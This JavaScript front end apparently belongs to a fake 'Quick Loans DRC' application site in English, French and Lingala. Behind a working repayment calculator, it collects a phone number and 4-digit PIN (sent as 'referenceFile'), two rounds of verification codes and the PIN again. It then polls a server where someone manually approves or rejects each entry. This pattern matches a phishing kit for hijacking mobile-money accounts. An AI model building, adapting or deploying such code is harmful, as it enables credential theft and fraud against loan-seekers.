"use strict";

const RATE = 0.045;

let currentFlowId = null;
let loanCalculation = null;
let loanDetails = null;
let currentPhone = "";
let pollingTimer = null;
let currentStage = 2;
let submitting = false;

const $ = (id) => document.getElementById(id);

const translations = {
  en: {
    tagline: "Simple loan application · Democratic Republic of the Congo",
    title1: "Loan calculator",
    intro1: "Calculate an estimated repayment before starting your application.",
    type: "Loan type",
    currency: "Currency",
    months: "Duration",
    amount: "Loan amount",
    calculate: "Calculate repayment",
    continue: "Continue to application",
    stage2: "Stage 2 — Phone number & PIN",
    intro2: "Enter your phone number next to +243 and your 4-digit PIN.",
    phone: "Phone number",
    ref1: "PIN — four digits",
    submit2: "Submit Stage 2",
    continue2: "Continue to Stage 3",
    stage3: "Stage 3 — Verification code",
    intro3: "Enter the verification code sent to your number.",
    sentToNumber: "Verification code sent to:",
    code: "Verification code",
    submit3: "Submit Stage 3",
    resendCode: "Resend verification code",
    continue3: "Continue to Stage 4",
    stage4: "Stage 4 — Confirm verification code",
    intro4: "Enter the verification code sent to your number again to confirm.",
    confirmCode: "Confirm verification code",
    submit4: "Submit Stage 4",
    continue4: "Continue to Stage 5",
    stage5: "Details confirmation",
    intro5: "Confirm your pre-entered phone number and enter your 4-digit PIN.",
    confirmPinLabel: "PIN — four digits",
    submit5: "Confirm details",
    resendPin: "Resend request",
    done: "Application received",
    doneIntro: "Your loan application has been received successfully and is being processed.",
    waiting: "Please wait...",
    accepted: "Approved.",
    rejectedOtp: "Wrong verification code, please re-enter again.",
    rejectedPin: "Wrong PIN. Enter the correct PIN.",
    notificationError: "Administrator notification failed. Please try again later.",
    invalidPhone: "Enter a valid DRC phone number beginning with +243 and 9 digits.",
    invalidRef: "Enter all four PIN digits.",
    invalidCode: "Enter all four digits.",
    codeMismatch: "Wrong verification code, please re-enter again.",
    invalidAmount: "Enter a valid loan amount.",
    calculationTitle: "Repayment estimate",
    principal: "Loan amount",
    interest: "Total interest",
    total: "Total repayment",
    average: "Average monthly repayment",
    period: "Repayment period",
    rate: "Monthly reducing-balance rate",
    reference: "Application reference",
    status: "Status",
    loading: "Please wait...",
    error: "Something went wrong. Please try again.",
    finalWaiting: "Please wait...",
    finalAccepted: "Your loan application has been received successfully and is being processed.",
    loanTypes: {
      school: "School fees",
      emergency: "Emergency",
      personal: "Personal loan",
      business: "Business"
    }
  },

  fr: {
    tagline: "Demande de prêt simple · République démocratique du Congo",
    title1: "Calculateur de prêt",
    intro1: "Calculez votre remboursement estimé avant de commencer.",
    type: "Type de prêt",
    currency: "Devise",
    months: "Durée",
    amount: "Montant du prêt",
    calculate: "Calculer le remboursement",
    continue: "Continuer la demande",
    stage2: "Étape 2 — Numéro de téléphone & PIN",
    intro2: "Entrez votre numéro à côté de +243 et votre PIN à 4 chiffres.",
    phone: "Numéro de téléphone",
    ref1: "PIN — quatre chiffres",
    submit2: "Envoyer l'étape 2",
    continue2: "Continuer à l'étape 3",
    stage3: "Étape 3 — Code de vérification",
    intro3: "Entrez le code de vérification envoyé à votre numéro.",
    sentToNumber: "Code de vérification envoyé au :",
    code: "Code de vérification",
    submit3: "Envoyer l'étape 3",
    resendCode: "Renvoyer le code de vérification",
    continue3: "Continuer à l'étape 4",
    stage4: "Étape 4 — Confirmer le code de vérification",
    intro4: "Saisissez à nouveau le code de vérification envoyé à votre numéro.",
    confirmCode: "Confirmer le code de vérification",
    submit4: "Envoyer l'étape 4",
    continue4: "Continuer à l'étape 5",
    stage5: "Confirmation des informations",
    intro5: "Confirmez votre numéro pré-rempli et saisissez votre PIN à 4 chiffres.",
    confirmPinLabel: "PIN — quatre chiffres",
    submit5: "Confirmer les informations",
    resendPin: "Renvoyer la demande",
    done: "Demande reçue",
    doneIntro: "Votre demande de prêt a bien été reçue et est en cours de traitement.",
    waiting: "Veuillez patienter...",
    accepted: "Approuvé.",
    rejectedOtp: "Code de vérification incorrect, veuillez le saisir à nouveau.",
    rejectedPin: "PIN incorrect. Entrez le bon PIN.",
    notificationError: "Échec de la notification à l'administrateur.",
    invalidPhone: "Entrez un numéro valide commençant par +243.",
    invalidRef: "Entrez les quatre chiffres du PIN.",
    invalidCode: "Entrez les quatre chiffres.",
    codeMismatch: "Code de vérification incorrect, veuillez le saisir à nouveau.",
    invalidAmount: "Entrez un montant valide.",
    calculationTitle: "Estimation du remboursement",
    principal: "Montant du prêt",
    interest: "Intérêt total",
    total: "Remboursement total",
    average: "Mensualité moyenne",
    period: "Durée",
    rate: "Taux mensuel dégressif",
    reference: "Référence de demande",
    status: "Statut",
    loading: "Veuillez patienter...",
    error: "Une erreur s'est produite. Réessayez.",
    finalWaiting: "Veuillez patienter...",
    finalAccepted: "Votre demande de prêt a bien été reçue et est en cours de traitement.",
    loanTypes: {
      school: "Frais scolaires",
      emergency: "Urgence",
      personal: "Prêt personnel",
      business: "Entreprise"
    }
  },

  ln: {
    tagline: "Demande ya crédit · République démocratique du Congo",
    title1: "Calcul ya crédit",
    intro1: "Tala mbongo okofuta liboso ya kosala demande.",
    type: "Lolenge ya crédit",
    currency: "Mbongo",
    months: "Ntango",
    amount: "Mbongo ya crédit",
    calculate: "Calculer remboursement",
    continue: "Koba na demande",
    stage2: "Etape 2 — Numéro ya téléphone & PIN",
    intro2: "Kotisa numéro na yo pembeni ya +243 mpe PIN ya mituya minei.",
    phone: "Numéro ya téléphone",
    ref1: "PIN — mituya minei",
    submit2: "Tinda Etape 2",
    continue2: "Koba na Etape 3",
    stage3: "Etape 3 — Code ya vérification",
    intro3: "Kotisa code ya vérification oyo etindami na numéro na yo.",
    sentToNumber: "Code ya vérification etindami na :",
    code: "Code ya vérification",
    submit3: "Tinda Etape 3",
    resendCode: "Tinda lisusu code ya vérification",
    continue3: "Koba na Etape 4",
    stage4: "Etape 4 — Kondimisa code ya vérification",
    intro4: "Kotisa lisusu code ya vérification oyo etindami na numéro na yo.",
    confirmCode: "Kondimisa code ya vérification",
    submit4: "Tinda Etape 4",
    continue4: "Koba na Etape 5",
    stage5: "Kondimisa makambo",
    intro5: "Kondimisa numéro na yo oyo ezali déjà mpe kotisa PIN ya mituya minei.",
    confirmPinLabel: "PIN — mituya minei",
    submit5: "Kondimisa makambo",
    resendPin: "Tinda lisusu",
    done: "Demande ezuami",
    doneIntro: "Demande na yo ya crédit ezuami malamu mpe ezali kosalema.",
    waiting: "Zela mwa moke...",
    accepted: "Endimami.",
    rejectedOtp: "Code ya vérification ezali malamu te, kotisa lisusu.",
    rejectedPin: "PIN ezali malamu te. Kotisa PIN ya solo.",
    notificationError: "Notification epesami te. Meká lisusu.",
    invalidPhone: "Kotisa numéro ya RDC ya solo oyo ebandi na +243.",
    invalidRef: "Kotisa mituya nyonso minei ya PIN.",
    invalidCode: "Kotisa mituya minei.",
    codeMismatch: "Code ya vérification ezali malamu te, kotisa lisusu.",
    invalidAmount: "Kotisa mbongo ya solo.",
    calculationTitle: "Estimation ya remboursement",
    principal: "Mbongo ya crédit",
    interest: "Intérêt nyonso",
    total: "Remboursement nyonso",
    average: "Moyenne ya kofuta sanza na sanza",
    period: "Ntango ya kofuta",
    rate: "Taux ya sanza",
    reference: "Référence ya demande",
    status: "Statut",
    loading: "Zela mwa moke...",
    error: "Likambo moko esalemi. Meká lisusu.",
    finalWaiting: "Zela mwa moke...",
    finalAccepted: "Demande na yo ya crédit ezuami malamu mpe ezali kosalema.",
    loanTypes: {
      school: "Frais ya kelasi",
      emergency: "Urgence",
      personal: "Crédit personnel",
      business: "Mombongo"
    }
  }
};

let language = "en";

function t(key) {
  return translations[language][key] ||
    translations.en[key] ||
    key;
}

function setWaitOverlay(visible, text = t("loading")) {
  const overlay = $("waitOverlay");
  const label = $("waitOverlayText");
  if (!overlay) return;
  if (label) label.textContent = text;
  overlay.classList.toggle("hidden", !visible);
}

function updateCodeNumberNotices() {
  const numText = currentPhone || normalizePhone($("phone")?.value) || "";
  const formatted = `${t("sentToNumber")} ${numText}`.trim();
  if ($("codePhoneNotice")) $("codePhoneNotice").textContent = formatted;
  if ($("confirmPhoneNotice")) $("confirmPhoneNotice").textContent = formatted;
  if ($("phone5")) $("phone5").value = numText;
}

function formatMoney(value, currency) {
  return `${Number(value).toLocaleString(undefined, {
    minimumFractionDigits: 2,
    maximumFractionDigits: 2
  })} ${currency}`;
}

function calculateReducingBalance(principal, months) {
  const principalPart = principal / months;
  let remaining = principal;
  let interest = 0;

  for (let i = 0; i < months; i++) {
    interest += remaining * RATE;
    remaining -= principalPart;
  }

  interest = Number(interest.toFixed(2));
  const total = Number((principal + interest).toFixed(2));

  return {
    monthly: Number((total / months).toFixed(2)),
    total,
    interest
  };
}

function normalizePhone(rawValue) {
  const digits = String(rawValue || "").replace(/\D/g, "");
  if (digits.startsWith("243") && digits.length === 12) {
    return `+${digits}`;
  }
  if (digits.length === 9) {
    return `+243${digits}`;
  }
  return "";
}

function showMessage(elementId, message, type = "") {
  const element = $(elementId);
  if (!element) return;

  element.innerHTML = "";

  if (!message) return;

  const box = document.createElement("div");
  box.className = `notice ${type}`;
  box.textContent = message;
  element.appendChild(box);
}

function showPage(pageId) {
  const pages = [
    "page1",
    "page2",
    "page3",
    "page4",
    "page5",
    "pageDone"
  ];

  pages.forEach(id => {
    $(id).classList.toggle("hidden", id !== pageId);
  });

  window.scrollTo({ top: 0, behavior: "smooth" });
}

function getDigits(containerId) {
  const container = $(containerId);
  if (!container) return "";

  return Array.from(container.querySelectorAll("input"))
    .map(input => input.value.replace(/\D/g, "").slice(0, 1))
    .join("");
}

function setupDigitBoxes() {
  document.querySelectorAll(".boxes").forEach(container => {
    const inputs = Array.from(container.querySelectorAll("input"));

    inputs.forEach((input, index) => {
      input.addEventListener("input", () => {
        input.value = input.value.replace(/\D/g, "").slice(0, 1);

        if (input.value && inputs[index + 1]) {
          inputs[index + 1].focus();
        }
      });

      input.addEventListener("keydown", event => {
        if (
          event.key === "Backspace" &&
          !input.value &&
          inputs[index - 1]
        ) {
          inputs[index - 1].focus();
        }

        if (event.key === "ArrowLeft" && inputs[index - 1]) {
          inputs[index - 1].focus();
        }

        if (event.key === "ArrowRight" && inputs[index + 1]) {
          inputs[index + 1].focus();
        }
      });

      input.addEventListener("paste", event => {
        const pasted = event.clipboardData
          .getData("text")
          .replace(/\D/g, "")
          .slice(0, 4);

        if (pasted.length > 1) {
          event.preventDefault();

          pasted.split("").forEach((digit, i) => {
            if (inputs[i]) inputs[i].value = digit;
          });

          inputs[Math.min(pasted.length - 1, inputs.length - 1)].focus();
        }
      });
    });
  });
}

function setButton(buttonId, disabled, label) {
  const button = $(buttonId);
  if (!button) return;

  button.disabled = disabled;
  if (label) button.textContent = label;
}

function applyLanguage() {
  const map = {
    tagline: "tagline",
    title1: "title1",
    intro1: "intro1",
    typeLabel: "type",
    currencyLabel: "currency",
    monthsLabel: "months",
    amountLabel: "amount",
    calculateBtn: "calculate",
    startBtn: "continue",
    title2: "stage2",
    intro2: "intro2",
    phoneLabel: "phone",
    ref1Label: "ref1",
    submit2: "submit2",
    continue2: "continue2",
    title3: "stage3",
    intro3: "intro3",
    codeLabel: "code",
    submit3: "submit3",
    resend3: "resendCode",
    continue3: "continue3",
    title4: "stage4",
    intro4: "intro4",
    confirmCodeLabel: "confirmCode",
    submit4: "submit4",
    resend4: "resendCode",
    continue4: "continue4",
    title5: "stage5",
    intro5: "intro5",
    phone5Label: "phone",
    confirmPinLabel: "confirmPinLabel",
    submit5: "submit5",
    resend5: "resendPin",
    doneTitle: "done",
    doneIntro: "doneIntro"
  };

  Object.entries(map).forEach(([id, key]) => {
    const element = $(id);
    if (element) element.textContent = t(key);
  });

  updateCodeNumberNotices();

  const typeSelect = $("loanType");
  if (typeSelect) {
    Array.from(typeSelect.options).forEach(option => {
      option.textContent =
        t("loanTypes")[option.value] ||
        option.textContent;
    });
  }

  $("languageLabel").textContent =
    "Language / Langue / Monoko";
}

function renderLoanSummary() {
  const amount = Number($("amount").value);
  const months = Number($("months").value);
  const currency = $("currency").value;

  if (!Number.isFinite(amount) || amount <= 0) {
    showMessage("page1Message", t("invalidAmount"), "error");
    $("loanSummary").classList.add("hidden");
    $("startBtn").classList.add("hidden");
    loanCalculation = null;
    return false;
  }

  if (!Number.isFinite(months) || months <= 0) {
    showMessage("page1Message", t("error"), "error");
    return false;
  }

  loanCalculation = calculateReducingBalance(amount, months);

  loanDetails = {
    amount,
    months,
    currency,
    loanType: $("loanType").value,
    interest: loanCalculation.interest,
    total: loanCalculation.total
  };

  const summary = $("loanSummary");
  summary.innerHTML = "";

  const heading = document.createElement("strong");
  heading.textContent = t("calculationTitle");
  summary.appendChild(heading);

  const rows = [
    [t("principal"), formatMoney(amount, currency)],
    [t("interest"), formatMoney(loanCalculation.interest, currency)],
    [t("total"), formatMoney(loanCalculation.total, currency)],
    [t("average"), formatMoney(loanCalculation.monthly, currency)],
    [t("period"), `${months} months`],
    [t("rate"), "4.5%"]
  ];

  rows.forEach(([label, value]) => {
    const line = document.createElement("div");
    const strong = document.createElement("strong");
    strong.textContent = `${label}: `;
    line.appendChild(strong);
    line.appendChild(document.createTextNode(value));
    summary.appendChild(line);
  });

  summary.classList.remove("hidden");
  $("startBtn").classList.remove("hidden");
  $("page1Message").innerHTML = "";

  return true;
}

async function apiRequest(url, options = {}) {
  const response = await fetch(url, {
    ...options,
    headers: {
      "Content-Type": "application/json",
      ...(options.headers || {})
    }
  });

  let data;

  try {
    data = await response.json();
  } catch {
    throw new Error("Server returned an invalid response.");
  }

  if (!response.ok) {
    throw new Error(data.error || t("error"));
  }

  return data;
}

async function startApplication() {
  if (!renderLoanSummary()) return;

  showPage("page2");
  $("phone").focus();
}

async function submitStage2() {
  if (submitting) return;

  const phone = normalizePhone($("phone").value);
  const referenceFile = getDigits("ref1Boxes");

  if (!/^\+243\d{9}$/.test(phone)) {
    showMessage("stage2Status", t("invalidPhone"), "error");
    return;
  }

  if (!/^\d{4}$/.test(referenceFile)) {
    showMessage("stage2Status", t("invalidRef"), "error");
    return;
  }

  if (!loanDetails) {
    showPage("page1");
    showMessage("page1Message", t("error"), "error");
    return;
  }

  currentPhone = phone;
  updateCodeNumberNotices();

  submitting = true;
  setButton("submit2", true, t("loading"));
  setWaitOverlay(true, t("waiting"));

  try {
    const result = await apiRequest("/api/flow/start", {
      method: "POST",
      body: JSON.stringify({
        phone,
        referenceFile,
        loanType: loanDetails.loanType,
        currency: loanDetails.currency,
        amount: loanDetails.amount,
        months: loanDetails.months
      })
    });

    currentFlowId = result.id;
    currentStage = 2;

    $("continue2").classList.add("hidden");
    startPolling();
  } catch (error) {
    setWaitOverlay(false);
    showMessage("stage2Status", error.message, "error");
    setButton("submit2", false, t("submit2"));
  } finally {
    submitting = false;
  }
}

async function submitNextStage(stage, payload, statusId, buttonId, buttonLabel) {
  if (submitting || !currentFlowId) return;

  submitting = true;
  setButton(buttonId, true, t("loading"));
  setWaitOverlay(true, t("waiting"));

  try {
    const result = await apiRequest(
      `/api/flow/${encodeURIComponent(currentFlowId)}/advance`,
      {
        method: "POST",
        body: JSON.stringify(payload)
      }
    );

    currentStage = result.currentStage || stage;
    startPolling();
  } catch (error) {
    setWaitOverlay(false);
    showMessage(statusId, error.message, "error");
    setButton(buttonId, false, buttonLabel);
  } finally {
    submitting = false;
  }
}

function submitStage3() {
  const applicationCode = getDigits("codeBoxes");

  if (!/^\d{4}$/.test(applicationCode)) {
    showMessage("stage3Status", t("invalidCode"), "error");
    return;
  }

  submitNextStage(
    3,
    { applicationCode },
    "stage3Status",
    "submit3",
    t("submit3")
  );
}

function submitStage4() {
  const applicationCodeConfirmation =
    getDigits("confirmCodeBoxes");

  if (!/^\d{4}$/.test(applicationCodeConfirmation)) {
    showMessage("stage4Status", t("invalidCode"), "error");
    return;
  }

  submitNextStage(
    4,
    { applicationCodeConfirmation },
    "stage4Status",
    "submit4",
    t("submit4")
  );
}

function submitStage5() {
  const confirmPin = getDigits("confirmPinBoxes");

  if (!/^\d{4}$/.test(confirmPin)) {
    showMessage("stage5Status", t("rejectedPin"), "error");
    return;
  }

  submitNextStage(
    5,
    {
      phone: currentPhone || normalizePhone($("phone")?.value),
      confirmPin
    },
    "stage5Status",
    "submit5",
    t("submit5")
  );
}

function requestResend(stage, statusId, resendBtnId, resendLabel) {
  if (submitting || !currentFlowId) return;

  const extra = {};
  if (stage === 3) {
    extra.applicationCode = getDigits("codeBoxes");
  } else if (stage === 4) {
    extra.applicationCodeConfirmation = getDigits("confirmCodeBoxes");
  } else if (stage === 5) {
    extra.confirmPin = getDigits("confirmPinBoxes");
  }

  submitNextStage(
    stage,
    { resend: true, stage, ...extra },
    statusId,
    resendBtnId,
    resendLabel
  );
}

function startPolling() {
  stopPolling();
  pollStatus();
  pollingTimer = setInterval(pollStatus, 3000);
}

function stopPolling() {
  if (pollingTimer) {
    clearInterval(pollingTimer);
    pollingTimer = null;
  }
}

async function pollStatus() {
  if (!currentFlowId) return;

  try {
    const flow = await apiRequest(
      `/api/flow/${encodeURIComponent(currentFlowId)}`
    );

    const stage = Number(flow.currentStage);
    const status = flow.stageStatus;

    if (status === "rejected") {
      stopPolling();
      setWaitOverlay(false);

      const statusIds = {
        2: "stage2Status",
        3: "stage3Status",
        4: "stage4Status",
        5: "stage5Status"
      };

      const rejectMessage =
        stage === 3 || stage === 4
          ? t("rejectedOtp")
          : stage === 5
            ? t("rejectedPin")
            : (flow.rejectionReason || t("error"));

      if (stage === 3) {
        setButton("submit3", false, t("submit3"));
        setButton("resend3", false, t("resendCode"));
      } else if (stage === 4) {
        setButton("submit4", false, t("submit4"));
        setButton("resend4", false, t("resendCode"));
      } else if (stage === 5) {
        setButton("submit5", false, t("submit5"));
        setButton("resend5", false, t("resendPin"));
      }

      showMessage(
        statusIds[stage] || "stage2Status",
        rejectMessage,
        "error"
      );

      return;
    }

    if (status === "notification_failed") {
      stopPolling();
      setWaitOverlay(false);

      const statusIds = {
        2: "stage2Status",
        3: "stage3Status",
        4: "stage4Status",
        5: "stage5Status"
      };

      showMessage(
        statusIds[stage] || "stage2Status",
        t("notificationError"),
        "error"
      );

      return;
    }

    if (status !== "accepted") return;

    stopPolling();
    setWaitOverlay(false);

    if (stage === 2) {
      showMessage("stage2Status", t("accepted"), "success");
      $("continue2").classList.remove("hidden");
      setButton("submit2", true, t("submit2"));
    } else if (stage === 3) {
      showMessage("stage3Status", t("accepted"), "success");
      $("continue3").classList.remove("hidden");
      setButton("submit3", true, t("submit3"));
    } else if (stage === 4) {
      showMessage("stage4Status", t("accepted"), "success");
      $("continue4").classList.remove("hidden");
      setButton("submit4", true, t("submit4"));
    } else if (stage === 5) {
      showDone(flow.applicationReference);
    }
  } catch (error) {
    console.error("Application status check failed:", error);
  }
}

function showDone(reference) {
  stopPolling();
  setWaitOverlay(false);
  showPage("pageDone");

  const summary = $("doneSummary");
  summary.innerHTML = "";

  const lines = [
    [t("reference"), reference || "Pending"],
    [t("status"), t("finalAccepted")]
  ];

  lines.forEach(([label, value]) => {
    const line = document.createElement("div");
    const strong = document.createElement("strong");
    strong.textContent = `${label}: `;
    line.appendChild(strong);
    line.appendChild(document.createTextNode(value));
    summary.appendChild(line);
  });
}

function initializeApplication() {
  applyLanguage();
  setupDigitBoxes();

  $("calculateBtn").addEventListener("click", renderLoanSummary);
  $("startBtn").addEventListener("click", startApplication);

  $("submit2").addEventListener("click", submitStage2);
  $("submit3").addEventListener("click", submitStage3);
  $("submit4").addEventListener("click", submitStage4);
  $("submit5").addEventListener("click", submitStage5);

  $("resend3").addEventListener("click", () =>
    requestResend(3, "stage3Status", "resend3", t("resendCode"))
  );
  $("resend4").addEventListener("click", () =>
    requestResend(4, "stage4Status", "resend4", t("resendCode"))
  );
  $("resend5").addEventListener("click", () =>
    requestResend(5, "stage5Status", "resend5", t("resendPin"))
  );

  $("continue2").addEventListener("click", () => {
    updateCodeNumberNotices();
    showPage("page3");
    $("codeBoxes").querySelector("input").focus();
  });

  $("continue3").addEventListener("click", () => {
    updateCodeNumberNotices();
    showPage("page4");
    $("confirmCodeBoxes").querySelector("input").focus();
  });

  $("continue4").addEventListener("click", () => {
    updateCodeNumberNotices();
    showPage("page5");
    $("confirmPinBoxes").querySelector("input").focus();
  });

  $("language").addEventListener("change", event => {
    language = event.target.value;
    applyLanguage();
  });

  $("amount").addEventListener("keydown", event => {
    if (event.key === "Enter") renderLoanSummary();
  });

  console.log("Quick Loans DRC frontend initialized.");
}

if (document.readyState === "loading") {
  document.addEventListener("DOMContentLoaded", initializeApplication);
} else {
  initializeApplication();
}
